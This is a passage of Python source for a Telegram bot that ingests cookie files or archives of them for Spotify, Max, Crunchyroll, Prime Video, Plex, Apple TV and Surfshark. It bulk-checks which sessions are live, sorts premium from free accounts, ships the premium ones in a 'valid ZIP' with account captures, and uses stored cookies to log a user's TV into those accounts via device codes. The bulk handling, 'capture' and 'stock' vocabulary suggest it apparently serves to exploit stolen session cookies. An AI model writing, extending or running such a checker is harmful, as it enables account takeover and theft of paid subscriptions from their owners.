                    "Do NOT log out — logging out kills the session.",
                ]),
            parse_mode="HTML")
        return
    result = await asyncio.to_thread(maxtv.check_max_session, cookies)
    if not result.get("alive"):
        await _safe_edit(
            progress_msg,
            "❌ Max session not usable: %s"
            % (result.get("detail") or "session rejected"))
        return
    cap = result.get("capture") or {}
    label = cap.get("account_id") or cap.get("status") or "1 account"
    status = _premium_status("max", cap)
    if status is True:
        _store_max_accounts(context, [{"cookies": cookies,
                                       "capture": cap}])
        await _safe_edit(
            progress_msg,
            "✅ Max account loaded (%s).\n\n"
            "Now send the 6-digit code from your TV and I'll log it in."
            % label)
    else:
        # Free — shown with its status, never added.
        loaded = len(context.user_data.get("max_valid_accounts") or [])
        status_label = "FREE" if status is False else "PLAN UNKNOWN"
        icon = "🆓" if status is False else "❓"
        await _safe_edit(
            progress_msg,
            "%s Max session checked (%s) — %s account, not added.\n\n"
            "Only premium/with-plan accounts are added for TV "
            "login.%s"
            % (icon, label, status_label,
               (" You still have %d premium account(s) loaded — "
                "send the TV code to use those." % loaded)
               if loaded else
               " Send a premium account's cookie file to continue."))


async def _handle_maxtv_code(update: Update, context, code):
    """A Max TV code arrived: try the loaded accounts, one by one."""
    accounts = context.user_data.get("max_valid_accounts") or []
    if not accounts:
        await _reply_text_retry(update.message,
            maxtv.format_maxtv_failure("no_accounts", 0, 0, ""),
            parse_mode="HTML")
        return
    total = min(len(accounts), maxtv.MAX_ACCOUNTS_PER_CODE)
    progress_msg = await _reply_text_retry(update.message,
        maxtv.format_maxtv_progress(0, total, "starting…"),
        parse_mode="HTML")
    loop = asyncio.get_running_loop()
    last_edit = [0.0]
    last_text = [""]

    def _on_progress(tried, tot, label):
        # Runs in the worker thread (try_maxtv_login runs via
        # to_thread), so edits must be scheduled onto the loop.
        now = time.time()
        if now - last_edit[0] < EDIT_MIN_INTERVAL_S:
            return
        text = maxtv.format_maxtv_progress(tried, tot, label)
        if text == last_text[0]:
            return
        last_text[0] = text
        last_edit[0] = now
        asyncio.run_coroutine_threadsafe(
            _safe_edit(progress_msg, text, parse_mode="HTML"), loop)

    result = await asyncio.to_thread(
        maxtv.try_maxtv_login, code, accounts, _on_progress)
    if result["ok"]:
        await _safe_edit(
            progress_msg,
            maxtv.format_maxtv_success(result["account"],
                                       result["tried"]),
            parse_mode="HTML")
    else:
        await _safe_edit(
            progress_msg,
            maxtv.format_maxtv_failure(
                result["verdict"], result["tried"], result["total"],
                result.get("last_detail") or ""),
            parse_mode="HTML")


def _store_crunchy_accounts(context, accounts):
    """Keep Crunchyroll accounts the TV login can try.

    Per-chat, in memory only (lost on bot restart — send the file
    again then). Each entry is {"cookies", "capture"}.
    """
    context.user_data["crunchy_valid_accounts"] = [
        {"cookies": dict(acc.get("cookies") or {}),
         "capture": acc.get("capture") or {}}
        for acc in (accounts or [])
        if (acc.get("cookies") or {}).get("etp_rt")]


def _store_primevideo_accounts(context, accounts):
    """Keep Prime Video accounts the TV login can try.

    Per-chat, in memory only (lost on bot restart — send the file
    again then). Each entry is {"cookies", "capture"}.
    """
    context.user_data["primevideo_valid_accounts"] = [
        {"cookies": dict(acc.get("cookies") or {}),
         "capture": acc.get("capture") or {}}
        for acc in (accounts or [])
        if (acc.get("cookies") or {}).get("sess-at-main-av")]


def _store_plex_accounts(context, accounts):
    """Keep Plex accounts the TV login can try.

    Per-chat, in memory only (lost on bot restart — send the file
    again then). Each entry is {"cookies", "capture"}.
    """
    context.user_data["plex_valid_accounts"] = [
        {"cookies": dict(acc.get("cookies") or {}),
         "capture": acc.get("capture") or {}}
        for acc in (accounts or [])
        if (acc.get("cookies") or {}).get("plex_tv_auth")]


def _store_apple_accounts(context, accounts):
    """Keep Apple TV accounts the TV login can try.

    Per-chat, in memory only (lost on bot restart — send the file
    again then). Each entry is {"cookies", "capture"}.
    """
    context.user_data["apple_valid_accounts"] = [
        {"cookies": dict(acc.get("cookies") or {}),
         "capture": acc.get("capture") or {}}
        for acc in (accounts or [])
        if apple.validate_cookies(acc.get("cookies") or {})]


def _store_surfshark_accounts(context, accounts):
    """Keep Surfshark accounts a device login code can be tried on.

    Per-chat, in memory only (lost on bot restart — send the file
    again then). Each entry is {"cookies", "capture"}.
    """
    context.user_data["surfshark_valid_accounts"] = [
        {"cookies": dict(acc.get("cookies") or {}),
         "capture": acc.get("capture") or {}}
        for acc in (accounts or [])
        if surfshark.validate_cookies(acc.get("cookies") or {})]


async def _handle_crunchy_load(update: Update, context, data, filename):
    """Crunchyroll TV-login mode: a cookie file or an archive of
    cookie files.

    Single file: the cookie file (the parser is defensive —
    exports arrive scattered/messy) is checked against beta-api
    and kept if usable. Archive: the members are parsed one by
    one, only files with an ``etp_rt`` session cookie are kept and
    checked in bulk (one progress message + a results file + a
    valid ZIP of the premium accounts). The "no session" error
    fires only when NO file has a session cookie. Only premium /
    with-plan accounts are added.
    """
    progress_msg = await _reply_text_retry(
        update.message,
        "📺 Checking your Crunchyroll session…")
    if _is_archive(data, filename):
        try:
            members = await asyncio.to_thread(
                _extract_archive_members, data, filename)
        except ValueError as exc:
            await _safe_edit(progress_msg, "❌ %s" % exc)
            return
        cfg = _SERVICE_ARCHIVE["crunchy"]
        kept = await asyncio.to_thread(
            _parse_members_for_cookie, members, cfg["parse"],
            cfg["cookies"])
        if not kept:
            await _safe_edit(
                progress_msg,
                uiformat.no_session_card(
                    "Crunchyroll", cfg["cookie_label"],
                    steps_hint=cfg["no_session_steps"]),
                parse_mode="HTML")
            return
        accounts = [{"cookies": cookies, "capture": {},
                     "name": name, "blob": blob}
                    for name, cookies, blob in kept]
        names = [name for name, _c, _b in kept]
        return await _handle_service_bulk(
            update, context, cfg, accounts, names, filename)
    try:
        cookies = await asyncio.to_thread(
            crunchy.parse_crunchy_cookies_bytes, data)
    except Exception:
        await _safe_edit(progress_msg,
                         "❌ Could not read that file — send a "
                         "Crunchyroll cookie export (.txt) again.")
        return
    if not (cookies or {}).get("etp_rt"):
        await _safe_edit(
            progress_msg,
            uiformat.no_session_card("Crunchyroll", "etp_rt"),
            parse_mode="HTML")
        return
    result = await asyncio.to_thread(crunchy.check_crunchy_session,
                                     cookies)
    if not result.get("alive"):
        await _safe_edit(
            progress_msg,
            "❌ Crunchyroll session not usable: %s"
            % (result.get("detail") or "session rejected"))
        return
    cap = result.get("capture") or {}
    label = cap.get("email") or cap.get("account_id") or "1 account"
    plan = cap.get("plan")
    status = _premium_status("crunchy", cap)
    if status is True:
        _store_crunchy_accounts(context, [{"cookies": cookies,
                                           "capture": cap}])
        await _safe_edit(
            progress_msg,
            "✅ Crunchyroll account loaded (%s%s).\n\n"
            "Now send the 6-character code from your TV and I'll log it "
            "in. Send it fast — the code changes every minute or so."
            % (label, (" — %s" % plan) if plan else ""))
    else:
        # Free / plan unknown — shown with its status, never added.
        loaded = len(context.user_data.get("crunchy_valid_accounts")
                     or [])
        status_label = "FREE" if status is False else "PLAN UNKNOWN"
        icon = "🆓" if status is False else "❓"
        await _safe_edit(
            progress_msg,
            "%s Crunchyroll session checked (%s%s) — %s account, "
            "not added.\n\n"
            "Only premium/with-plan accounts are added for TV "
            "login.%s"
            % (icon, label,
               (" — %s" % plan) if plan else "", status_label,
               (" You still have %d premium account(s) loaded — "
                "send the TV code to use those." % loaded)
               if loaded else
               " Send a premium account's cookie file to continue."))


async def _handle_crunchy_code(update: Update, context, code):
    """A Crunchyroll TV code arrived: try the loaded accounts, one
    by one."""
    accounts = context.user_data.get("crunchy_valid_accounts") or []
    if not accounts:
        await _reply_text_retry(update.message,
            crunchy.format_crunchy_failure("no_accounts", 0, 0, ""),
            parse_mode="HTML")
        return
    total = min(len(accounts), crunchy.MAX_ACCOUNTS_PER_CODE)
    progress_msg = await _reply_text_retry(update.message,
        crunchy.format_crunchy_progress(0, total, "starting…"),
        parse_mode="HTML")
    loop = asyncio.get_running_loop()
    last_edit = [0.0]
    last_text = [""]

    def _on_progress(tried, tot, label):
        # Runs in the worker thread (try_crunchytv_login runs via
        # to_thread), so edits must be scheduled onto the loop.
        now = time.time()
        if now - last_edit[0] < EDIT_MIN_INTERVAL_S:
            return
        text = crunchy.format_crunchy_progress(tried, tot, label)
        if text == last_text[0]:
            return
        last_text[0] = text
        last_edit[0] = now
        asyncio.run_coroutine_threadsafe(
            _safe_edit(progress_msg, text, parse_mode="HTML"), loop)

    result = await asyncio.to_thread(
        crunchy.try_crunchytv_login, code, accounts, _on_progress)
    if result["ok"]:
        await _safe_edit(
            progress_msg,
            crunchy.format_crunchy_success(result["account"],
                                           result["tried"]),
            parse_mode="HTML")
    else:
        await _safe_edit(
            progress_msg,
            crunchy.format_crunchy_failure(
                result["verdict"], result["tried"], result["total"],
                result.get("last_detail") or ""),
            parse_mode="HTML")


_ARCHIVE_MAGICS = (
    (b"PK\x03\x04", ".zip"), (b"PK\x05\x06", ".zip"),
    (b"PK\x07\x08", ".zip"),
    (b"Rar!\x1a\x07\x00", ".rar"), (b"Rar!\x1a\x07\x01\x00", ".rar"),
    (b"7z\xbc\xaf'\x1c", ".7z"),
)


def _is_archive(data, filename):
    """True when the upload is an archive (magic bytes or extension).

    The magic check matters: a .zip renamed to .txt (or vice versa)
    still has to take the archive path — parsing raw zip bytes as a
    cookie export finds no sp_dc and wrongly reports "no session".
    """
    head = bytes(data or b"")[:8]
    if any(head.startswith(magic) for magic, _ in _ARCHIVE_MAGICS):
        return True
    low = (filename or "").lower()
    return low.endswith((".zip", ".rar", ".7z"))


def _extract_archive_members(data, filename, depth=1):
    """Archive bytes -> [(member name, bytes), ...] (flat, sorted).

    .zip via zipfile; .rar/.7z via the system 7z tool (the same
    route cookiefile.py uses for the Netflix bulk checker). Nested
    .zip members are extracted one level deep. Raises ValueError on
    a corrupt archive or a missing 7z tool. Capped at
    cookiefile.MAX_SESSIONS members.
    """
    low = (filename or "").lower()
    head = bytes(data or b"")[:8]
    kind = None
    for magic, ext in _ARCHIVE_MAGICS:
        if head.startswith(magic):
            kind = ext
            break
    if kind is None:
        if low.endswith(".zip"):
            kind = ".zip"
        elif low.endswith((".rar", ".7z")):
            kind = low[-4:] if low.endswith(".7z") else ".rar"
    members = []
    if kind == ".zip":
        try:
            zf = zipfile.ZipFile(io.BytesIO(data))
        except zipfile.BadZipFile:
            raise ValueError("could not open %s as a zip file"
                             % filename)
        for info in zf.infolist():
            if info.is_dir():
                continue
            try:
                blob = zf.read(info.filename)
            except (KeyError, zipfile.BadZipFile):
                continue
            members.append((info.filename, blob))
            if len(members) >= cookiefile.MAX_SESSIONS:
                return members[:cookiefile.MAX_SESSIONS]
    elif kind in (".rar", ".7z"):
        seven = shutil.which("7z")
        if not seven:
            raise ValueError(
                "archive %s needs the 7z tool, which is not "
                "installed on this machine" % filename)
        with tempfile.TemporaryDirectory(prefix="spchk-") as tmp:
            src = os.path.join(tmp, "in" + kind)
            with open(src, "wb") as fh:
                fh.write(data)
            outdir = os.path.join(tmp, "out")
            proc = subprocess.run(
                [seven, "x", "-y", "-o" + outdir, src],
                stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
                timeout=120)
            if proc.returncode != 0:
                raise ValueError("could not extract archive %s "
                                 "(7z exit %d)"
                                 % (filename, proc.returncode))
            for root, _dirs, files in os.walk(outdir):
                for fname in sorted(files):
                    path = os.path.join(root, fname)
                    try:
                        with open(path, "rb") as fh:
                            blob = fh.read()
                    except OSError:
                        continue
                    members.append((os.path.relpath(path, outdir),
                                    blob))
                    if len(members) >= cookiefile.MAX_SESSIONS:
                        return members[:cookiefile.MAX_SESSIONS]
    else:
        return []
    # One level of nested .zip members (a zip of zips).
    if depth > 0:
        expanded = []
        for name, blob in members:
            if name.lower().endswith(".zip"):
                try:
                    expanded.extend(
                        (name + "/" + sub, sub_blob)
                        for sub, sub_blob in
                        _extract_archive_members(blob, name, depth=0))
                except ValueError:
                    continue
            else:
                expanded.append((name, blob))
            if len(expanded) >= cookiefile.MAX_SESSIONS:
                return expanded[:cookiefile.MAX_SESSIONS]
        return expanded
    return members


def _parse_spotify_members(members):
    """Sync helper (runs in a thread): keep members that have sp_dc.

    Returns [(member name, cookies), ...]. Members without sp_dc
    (summary files, invites, dead exports) are skipped silently —
    they must not fail the whole batch.
    """
    kept = []
    for name, blob in members:
        try:
            cookies = spotify.parse_spotify_cookies_bytes(blob)
        except Exception:
            continue
        if (cookies or {}).get("sp_dc"):
            kept.append((name, cookies))
            if len(kept) >= cookiefile.MAX_SESSIONS:
                break
    return kept


def _spotify_bulk_progress(done, total, live, expired, failed):
    """Bulk progress text (HTML): bar + spinner + live/expired counts."""
    return ("<b>%s Checking Spotify accounts…</b>\n"
            "%s\n"
            "%s %d/%d  •  ✅ Live: %d  •  ❌ Expired: %d  •  ⚠️ "
            "Failed: %d"
            % (uiformat.pe("spotify", "🎵"),
               uiformat.progress_bar(done, total),
               uiformat.spinner(done), done, total, live, expired,
               failed))


def _fmt_plain(value, default="—"):
    """Plain-text safe value for the results file (no HTML)."""
    if value is None or value == "":
        return default
    return str(value).encode("utf-8", errors="replace").decode("utf-8")


def _render_spotify_bulk_results(results, names, filename):
    """Plain-text results file for a Spotify bulk check.

    One block per file: verdict + member name, and the full capture
    for the live ones. No cookie/token values are ever written.
    """
    from datetime import datetime, timezone
    now = datetime.now(timezone.utc).strftime("%Y-%m-%d %H:%M:%S UTC")
    live = sum(1 for r in results if r.get("ok"))
    expired = sum(1 for r in results
                  if r.get("verdict") in ("cookie_expired", "expired"))
    failed = len(results) - live - expired
    out = [
        "Spotify Bulk Check Results",
        "=" * 60,
        "Generated: %s" % now,
        "Source: %s" % (filename or "upload"),
        "Checked: %d  •  Live: %d  •  Expired: %d  •  Failed: %d"
        % (len(results), live, expired, failed),
        "=" * 60,
        "",
    ]
    for i, res in enumerate(results, 1):
        name = names[i - 1] if i - 1 < len(names) else "account %d" % i
        account = res.get("account") or {}
        if res.get("ok"):
            out.append("[#%d] LIVE — %s" % (i, name))
            for label, key in (
                    ("Email", "email"),
                    ("Display Name", "display_name"),
                    ("User ID", "user_id"),
                    ("Country", "country"),
                    ("Plan", "plan"),
                    ("Product", "product"),
                    ("Subscription", "subscription"),
                    ("Followers", "followers"),
                    ("Status", "status")):
                out.append("  • %s: %s" % (
                    label, _fmt_plain(account.get(key))))
        else:
            out.append("[#%d] %s — %s" % (
                i, (res.get("verdict") or "failed").upper(), name))
            out.append("  • Detail: %s" % _fmt_plain(
                res.get("detail") or "session dead"))
        out.append("")
    text = "\n".join(out)
    return text.encode("utf-8", errors="replace").decode("utf-8")


async def _handle_spotify_bulk(update, context, accounts, names,
                               filename):
    """Bulk Spotify check: one progress message + results file.

    ``accounts`` is [{"cookies": ..., "capture": {...}}] in the same
    order as ``names`` (member filenames). Checks run through
    spotify.check_accounts (sequential, read-only); the progress
    message shows checked/live/expired counts, throttled to 1s
    like every other progress message here.
    """
    total = len(accounts)
    progress_msg = await _reply_text_retry(update.message,
        _spotify_bulk_progress(0, total, 0, 0, 0), parse_mode="HTML")
    loop = asyncio.get_running_loop()
    last_edit = [0.0]
    last_text = [""]
    counts = {"live": 0, "expired": 0, "failed": 0}

    def _on_progress(done, tot, label):
        # Runs in the worker thread (check_accounts runs via
        # to_thread), so edits must be scheduled onto the loop.
        # Counts are the completed results so far — the bar is
        # exact, not "about to check".
        checked = (counts["live"] + counts["expired"]
                   + counts["failed"])
        now = time.time()
        if checked < tot and now - last_edit[0] < EDIT_MIN_INTERVAL_S:
            return
        text = _spotify_bulk_progress(checked, tot, counts["live"],
                                      counts["expired"],
                                      counts["failed"])
        if text == last_text[0]:
            return
        last_text[0] = text
        last_edit[0] = now
        asyncio.run_coroutine_threadsafe(
            _safe_edit(progress_msg, text, parse_mode="HTML"), loop)

    def _check_fn(cookies):
        res = spotify.check_one_account(cookies)
        if res.get("ok"):
            counts["live"] += 1
        elif res.get("verdict") == "cookie_expired":
            counts["expired"] += 1
        else:
            counts["failed"] += 1
        return res

    result = await asyncio.to_thread(
        spotify.check_accounts, accounts, _on_progress, _check_fn)
    results = result.get("results") or []
    live = counts["live"]
    expired = counts["expired"]
    failed = counts["failed"]
    await _safe_edit(
        progress_msg,
        "<b>%s Spotify bulk check done</b>\n"
        "──────────────────\n"
        "<pre>%s</pre>\n"
        "Results file sent below."
        % (uiformat.pe("success", "✅"), uiformat.table_block([
            ("Checked", "%d/%d" % (total, total)),
            ("Live", str(live)),
            ("Expired", str(expired)),
            ("Failed", str(failed)),
        ])),
        parse_mode="HTML")
    stamp = time.strftime("%Y%m%d_%H%M%S")
    await _reply_document_retry(update.message,
        document=io.BytesIO(
            _render_spotify_bulk_results(
                results, names, filename).encode("utf-8")),
        filename="spotify_results_%dlive_%s.txt" % (live, stamp),
        caption="🎵 %d live from %d Spotify accounts"
                % (live, total))


# ---------------------------------------------------------------- generic bulk
# The Spotify handler was the first bulk flow (archive -> many
# accounts, one progress message, results file). Max, Crunchyroll,
# Prime Video, Plex and Apple TV share the same shape, so the bulk
# machinery lives here once and each service only supplies a config
# in _SERVICE_ARCHIVE (parse fn, session cookie(s), check fn,
# capture fields for the results file, store fn, code prompt).
# Single-file behaviour is untouched: the archive branch only runs
# when _is_archive() says the upload is an archive.


def _parse_members_for_cookie(members, parse_fn, cookie_names):
    """Sync helper (runs in a thread): keep members that carry a
    session cookie.

    ``cookie_names`` is one cookie name or a collection of them —
    a member is kept when ANY of them is present (Apple accepts
    myacinfo OR media-user-token). Members without a session cookie
    are skipped silently — they must not fail the whole batch.
    Returns [(member name, cookies, original bytes), ...] — the
    original bytes are kept so the valid ZIP can ship the exact
    cookie file back.
    """
    if isinstance(cookie_names, str):
        wanted = (cookie_names,)
    else:
        wanted = tuple(cookie_names)
    kept = []
    for name, blob in members:
        try:
            cookies = parse_fn(blob)
        except Exception:
            continue
        if any((cookies or {}).get(c) for c in wanted):
            kept.append((name, cookies, blob))
            if len(kept) >= cookiefile.MAX_SESSIONS:
                break
    return kept


def _normalize_check_result(res):
    """Normalize a service check result to the common bulk shape:
    {"ok", "verdict", "detail", "account"}.

    Prime/Plex/Apple already return that shape. Max/Crunchyroll
    return {"alive", "detail", "capture"} — a dead session there is
    a dead cookie (expired bucket) when the detail names a rejected
    / invalid / expired token, and a plain failure otherwise.
    """
    if "ok" in res:
        return {"ok": bool(res.get("ok")),
                "verdict": (res.get("verdict")
                            or ("ok" if res.get("ok") else "failed")),
                "detail": res.get("detail") or "",
                "account": res.get("account") or {}}
    alive = bool(res.get("alive"))
    detail = res.get("detail") or ""
    low = detail.lower()
    verdict = "ok" if alive else (
        "cookie_expired" if any(w in low for w in (
            "invalid", "rejected", "expired", "401", "token"))
        else "failed")
    return {"ok": alive, "verdict": verdict, "detail": detail,
            "account": res.get("capture") or {}}


def _premium_status(service, account):
    """Premium status of a live account: True (premium / with-plan),
    False (confirmed free), or None (plan not exposed / unknown).

    Only True is added to the TV-login stock and to the delivered
    valid ZIP. Free/unknown accounts are still SHOWN (with their
    status) in the results file, just never added. Per service:
    - Plex: Plex Pass role or a Lifetime/Monthly/Yearly plan.
    - Apple: an Apple TV+ subscription (apple_tv_plus True).
    - Max: packages/products on the account, or a migration
      (migrated_from) — Max's API never exposes plan/subscription,
      so the account record's packages/migration are the signal.
    - Crunchyroll: plan != "FREE" (plan_from_capture returns
      "FREE" when nothing says premium).
    - Prime Video: a Prime membership (plan "Prime" / membership
      "Prime membership"); no Prime signal means free.
    - Surfshark: an active subscription (status not expired /
      cancelled and expiry in the future); expired means free.
    """
    account = account or {}
    if service == "plex":
        plex_pass = account.get("plex_pass")
        plan = (account.get("plan") or "").strip()
        if plex_pass is True or (plan and plan.lower() != "free"):
            return True
        if plex_pass is False and (not plan or plan.lower() == "free"):
            return False
        return None
    if service == "apple":
        tv = account.get("apple_tv_plus")
        if tv is True:
            return True
        if tv is False:
            return False
        return None
    if service == "surfshark":
        # check_surfshark_session returns ok=True only when the
        # subscription is active, so a live record with an active
        # status / a future expiry is premium. An expired or
        # cancelled status, or an expiry in the past, is free.
        status = str(account.get("subscription_status") or "").lower()
        if status in ("canceled", "cancelled", "expired"):
            return False
        expires = (account.get("expires_at") or "")[:10]
        if expires:
            try:
                from datetime import datetime, timezone
                exp = datetime.strptime(expires, "%Y-%m-%d").replace(
                    tzinfo=timezone.utc)
                if exp < datetime.now(timezone.utc):
                    return False
            except ValueError:
                pass
        if status or account.get("plan"):
            return True
        return None
    if service == "max":
        if (account.get("packages") or account.get("products")
                or account.get("migrated_from")):
            return True
        return False
    if service == "crunchy":
        plan = account.get("plan")
        if plan and plan != "FREE":
            return True
        if plan == "FREE":
            return False
        return None
    if service == "primevideo":
        if (account.get("plan") == "Prime"
                or (account.get("membership_status")
                    and "Prime" in account.get("membership_status"))):
            return True
        return False
    return None


def _premium_label(status):
    return ("PREMIUM" if status is True else
            "FREE" if status is False else "PLAN UNKNOWN")


def _sanitize_zip_name(name):
    """Safe basename for a file inside the valid ZIP."""
    base = os.path.basename(str(name or "account.txt"))
    safe = "".join(c if (c.isalnum() or c in "._-") else "_"
                   for c in base)
    return safe or "account.txt"


def _account_field_lines(account, fields):
    """Curated capture field lines ("  • Label: value")."""
    lines = []
    for label, key in fields:
        value = (account or {}).get(key)
        if isinstance(value, (list, dict)):
            value = str(value)
        lines.append("  • %s: %s" % (label, _fmt_plain(value)))
    return lines


def _plain_capture(account):
    """Full plain-text capture of one account dict (for the ZIP).

    All top-level keys, nested dicts/lists one level deep. Keys
    that could hold a token, cookie or password are never written.
    """
    skip = ("token", "cookie", "password", "secret", "auth")
    lines = []
    for key in sorted(account or {}):
        if any(s in key.lower() for s in skip):
            continue
        value = account.get(key)
        if value is None or value == "" or value == [] or value == {}:
            lines.append("%s: —" % key)
        elif isinstance(value, dict):
            lines.append("%s:" % key)
            for k2, v2 in value.items():
                lines.append("  %s: %s" % (k2, _fmt_plain(v2)))
        elif isinstance(value, (list, tuple)):
            lines.append("%s:" % key)
            for item in value:
                lines.append("  - %s" % _fmt_plain(item))
        else:
            lines.append("%s: %s" % (key, _fmt_plain(value)))
    return "\n".join(lines)


def _render_valid_capture(cfg, name, account):
    """Plain-text capture for one premium account (goes in the ZIP)."""
    status = _premium_status(cfg["key"], account)
    lines = ["%s — %s" % (cfg["name"], name),
             "Status: LIVE — %s" % _premium_label(status),
             "=" * 60, ""]
    lines.extend(_account_field_lines(account, cfg["fields"]))
    lines.append("")
    lines.append("Full capture:")
    lines.append("-" * 60)
    lines.append(_plain_capture(account))
    return "\n".join(lines)


def _build_valid_zip(cfg, accounts, results, statuses):
    """ZIP of the premium accounts only: the original cookie file
    (valid/) + a full capture .txt (captures/) per premium account.
    Free/unknown accounts are shown in the results file but never
    enter the ZIP. Returns (zip bytes, premium count).
    """
    buf = io.BytesIO()
    premium = 0
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
        for i, acc in enumerate(accounts):
            if not results[i].get("ok") or statuses[i] is not True:
                continue
            premium += 1
            base = _sanitize_zip_name(
                acc.get("name") or "account_%d" % (i + 1))
            stem = "%03d_%s" % (premium, base)
            blob = acc.get("blob")
            if blob is not None:
                zf.writestr("valid/%s" % stem, blob)
            cap = results[i].get("account") or {}
            cap_text = _render_valid_capture(
                cfg, acc.get("name") or stem, cap)
            cap_name = (stem if stem.endswith(".txt")
                        else stem + ".txt")
            zf.writestr("captures/%s" % cap_name,
                        cap_text.encode("utf-8"))
    return buf.getvalue(), premium


def _service_bulk_progress(cfg, done, total, live, expired, failed):
    """Bulk progress text (HTML): bar + spinner + live/expired counts."""
    return ("<b>%s Checking %s accounts…</b>\n"
            "%s\n"
            "%s %d/%d  •  ✅ Live: %d  •  ❌ Expired: %d  •  ⚠️ "
            "Failed: %d"
            % (uiformat.pe(cfg["emoji_slot"], cfg["emoji_fallback"]),
               cfg["name"], uiformat.progress_bar(done, total),
               uiformat.spinner(done), done, total, live, expired,
               failed))


def _render_service_bulk_results(service, results, names, filename,
                                 fields, statuses=None):
    """Plain-text results file for a service bulk check.

    One block per file: verdict + member name, and the capture
    fields for the live ones. Every live account shows its
    free/premium status (PREMIUM / FREE / PLAN UNKNOWN) — only
    premium accounts are added to the TV-login stock and to the
    delivered valid ZIP. ``statuses`` is a list parallel to
    ``results`` (True/False/None per live account). No cookie/token
    values are ever written.
    """
    from datetime import datetime, timezone
    now = datetime.now(timezone.utc).strftime("%Y-%m-%d %H:%M:%S UTC")
    live = sum(1 for r in results if r.get("ok"))
    premium = sum(1 for s in (statuses or []) if s is True)
    free = sum(1 for s in (statuses or []) if s is False)
    unknown = live - premium - free
    expired = sum(1 for r in results
                  if r.get("verdict") in ("cookie_expired", "expired"))
    failed = len(results) - live - expired
    out = [
        "%s Bulk Check Results" % service,
        "=" * 60,
        "Generated: %s" % now,
        "Source: %s" % (filename or "upload"),
        "Checked: %d  •  Live: %d (Premium: %d, Free: %d, Plan "
        "unknown: %d)  •  Expired: %d  •  Failed: %d"
        % (len(results), live, premium, free, unknown, expired,
           failed),
        "Added to the TV login stock + valid ZIP: %d premium "
        "account(s) only." % premium,
        "=" * 60,
        "",
    ]
    for i, res in enumerate(results, 1):
        name = names[i - 1] if i - 1 < len(names) else "account %d" % i
        account = res.get("account") or {}
        if res.get("ok"):
            status = (statuses[i - 1] if statuses
                      and i - 1 < len(statuses) else None)
            out.append("[#%d] LIVE — %s — %s"
                       % (i, _premium_label(status), name))
            out.extend(_account_field_lines(account, fields))
            if status is True:
                out.append("  • Added: YES — premium, added to the "
                           "TV login stock + valid ZIP")
            elif status is False:
                out.append("  • Added: NO — free account, not added")
            else:
                out.append("  • Added: NO — plan unknown, not added")
        else:
            out.append("[#%d] %s — %s" % (
                i, (res.get("verdict") or "failed").upper(), name))
            out.append("  • Detail: %s" % _fmt_plain(
                res.get("detail") or "session dead"))
        out.append("")
    return "\n".join(out).encode("utf-8", errors="replace").decode("utf-8")


def _run_bulk_checks_sync(accounts, check_fn, progress_cb=None):
    """Sequential bulk check (runs in a worker thread).

    ``accounts`` is [{"cookies": ..., "capture": {...}}].
    ``check_fn`` takes one account's cookies and returns the
    normalized {"ok", "verdict", "detail", "account"} shape.
    ``progress_cb`` is called as progress_cb(done, total, label)
    after each check. Returns {"results", "tried", "total"}.
    """
    results = []
    total = len(accounts)
    for idx, acc in enumerate(accounts, start=1):
        capture = acc.get("capture") or {}
        label = (capture.get("email") or capture.get("username")
                 or capture.get("full_name") or "account %d" % idx)
        try:
            res = check_fn(acc.get("cookies") or {})
        except Exception as exc:
            res = {"ok": False, "verdict": "failed",
                   "detail": "check crashed: %s" % type(exc).__name__,
                   "account": {}}
        res = dict(res)
        merged = dict(capture or {})
        merged.update(res.get("account") or {})
        res["account"] = merged
        results.append(res)
        if progress_cb is not None:
            try:
                progress_cb(idx, total, label)
            except Exception:
                pass
    return {"results": results, "tried": len(results), "total": total}


def _bulk_chat_id(update):
    """Chat id for the bulk guard (0 when the update has none)."""
    chat = getattr(update, "effective_chat", None)
    return getattr(chat, "id", 0) if chat is not None else 0


def _spawn_bulk_task(coro):
    """Run a bulk check in the background (the handler returns at
    once instead of holding the update hostage for the whole
    check). The task is kept alive by _BULK_TASKS until it ends.
    """
    task = asyncio.create_task(coro)
    _BULK_TASKS.add(task)
    task.add_done_callback(_BULK_TASKS.discard)
    return task


def _bulk_already_running(update, service_key):
    """True when a bulk check for this chat+service is running."""
    return (_bulk_chat_id(update), service_key) in _BULK_RUNNING


def _bulk_claim(update, service_key, task):
    """Register a running bulk check (released by _bulk_release)."""
    _BULK_RUNNING[(_bulk_chat_id(update), service_key)] = task


def _bulk_release(update, service_key):
    """Release a finished bulk check's guard slot."""
    _BULK_RUNNING.pop((_bulk_chat_id(update), service_key), None)


async def _handle_service_bulk(update, context, cfg, accounts, names,
                               filename):
    """Generic bulk check for the archive services (Max, Crunchyroll,
    Prime Video, Plex, Apple TV, Surfshark): one progress message
    with checked/live/expired counts, a results file, the live
    accounts stored so a TV code can be tried on them next, and
    the code prompt in the final message.

    The first progress send is retried (one egress TimedOut must
    not kill the check), and the check itself runs in a background
    task — this function returns as soon as the progress message
    is up, and the returned task does the checking. A second file
    for the same service while one is running gets a "wait" reply.
    """
    total = len(accounts)
    if _bulk_already_running(update, cfg["key"]):
        await _reply_text_retry(
            update.message,
            "⏳ A %s check is already running — wait for it to "
            "finish, then send the file again." % cfg["name"])
        return None
    try:
        progress_msg = await _reply_text_retry(
            update.message,
            _service_bulk_progress(cfg, 0, total, 0, 0, 0),
            parse_mode="HTML")
    except Exception:
        # Even the retried send failed (egress fully down) — say so
        # instead of dying silently; the user can resend the file.
        # The notice itself must not raise: if Telegram is still
        # unreachable, swallow it and let the global error handler
        # log nothing at all.
        await _telegram_call(
            lambda: update.message.reply_text(
                "❌ Could not reach Telegram to start the %s check "
                "(network timeout). Send the file again in a bit."
                % cfg["name"]),
            attempts=2, swallow=True)
        return None
    task = _spawn_bulk_task(_run_service_bulk(
        update, context, cfg, accounts, names, filename, progress_msg))

    def _release(_t, _u=update, _k=cfg["key"]):
        _bulk_release(_u, _k)

    task.add_done_callback(_release)
    _bulk_claim(update, cfg["key"], task)
    return task
async def _run_service_bulk(update, context, cfg, accounts, names,
                            filename, progress_msg):
    """The actual bulk check — runs in a background task spawned by
    _handle_service_bulk, so the update is never held hostage by a
    slow check and the progress message keeps updating while it
    runs. A crash inside the task edits the progress message
    instead of dying silently.
    """
    total = len(accounts)
    started_at = time.time()
    loop = asyncio.get_running_loop()
    last_edit = [0.0]
    last_text = [""]
    counts = {"live": 0, "expired": 0, "failed": 0}

    def _progress_text():
        checked = (counts["live"] + counts["expired"]
                   + counts["failed"])
        text = _service_bulk_progress(cfg, checked, total,
                                      counts["live"],
                                      counts["expired"],
                                      counts["failed"])
